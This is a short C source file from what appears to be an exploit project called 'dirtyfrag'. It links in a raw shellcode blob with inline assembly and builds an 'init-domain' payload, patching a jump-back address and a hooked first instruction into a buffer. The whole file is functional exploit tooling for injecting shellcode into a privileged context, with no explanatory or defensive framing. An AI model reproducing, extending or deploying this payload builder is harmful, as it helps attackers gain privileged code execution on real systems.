// SPDX-License-Identifier: GPL-2.0-only
// Build the init-domain shellcode payload from the linked shellcode blob.
#include "init_payload_builder.h"

#include <stdlib.h>
#include <string.h>

asm(
    ".section .data\n"
    ".global dw_blob_start\n.global dw_blob_end\n"
    "dw_blob_start:\n.incbin \"sc_blob.bin\"\n"
    "dw_blob_end:\n"
);
extern uint8_t dw_blob_start[], dw_blob_end[];

const uint8_t *dirtyfrag_payload_blob(size_t *out_len) {
    if (out_len) *out_len = (size_t)(dw_blob_end - dw_blob_start);
    return dw_blob_start;
}

uint8_t *dirtyfrag_build_init_payload(const struct dirtyfrag_hook_plan *plan,
                                      size_t *out_len) {
    if (!plan || !out_len) return NULL;
    if (plan->padded > DIRTYFRAG_MAX_PATCH_LEN ||
        plan->stage_len < DIRTYFRAG_BLOB_FIRST_INSN + 4) {
        return NULL;
    }
    uint8_t *buf = calloc(1, plan->padded);
    if (!buf) return NULL;
    memcpy(buf, dw_blob_start, plan->stage_len);
    memcpy(&buf[plan->stage_len - 4], &plan->jmpback, 4);
    memcpy(&buf[DIRTYFRAG_BLOB_FIRST_INSN], &plan->first_insn, 4);
    *out_len = plan->padded;
    return buf;
}
